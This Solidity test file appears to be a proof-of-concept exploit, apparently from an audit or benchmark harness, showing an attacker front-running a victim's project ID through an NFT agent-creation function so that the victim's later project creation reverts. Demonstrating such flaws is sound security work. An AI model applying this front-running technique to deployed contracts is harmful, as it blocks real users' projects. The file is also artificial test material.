// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_128_L06b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA11CE);
        address victim = address(0xB0B);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        // Admin sets up NFT contract and mints a token to the attacker.
        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        blueprint.setNFTContractAddress(address(nft));

        // Probe before: victim legitimately creates a project + proposal.
        bytes memory dataBefore = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            keccak256("victim-before"), "proposal", "url"
        );
        vm.prank(victim);
        bool okBefore = _probe("createProject", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe failed");

        // Attack: attacker front-runs victim's intended projectId via the NFT
        // agent-creation path, bypassing the proposal stage entirely.
        bytes32 pidVictim = keccak256("victim-project");
        vm.prank(attacker);
        blueprint.createAgentWithNFT(pidVictim, "proposal", attacker, "url", 1);

        // Probe after: victim's fresh project+proposal creation now reverts.
        bytes memory dataAfter = abi.encodeWithSignature(
            "createProjectIDAndProposalRequest(bytes32,string,string)",
            pidVictim, "proposal", "url"
        );
        vm.prank(victim);
        bool okAfter = _probe("createProject", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should fail");
    }
}
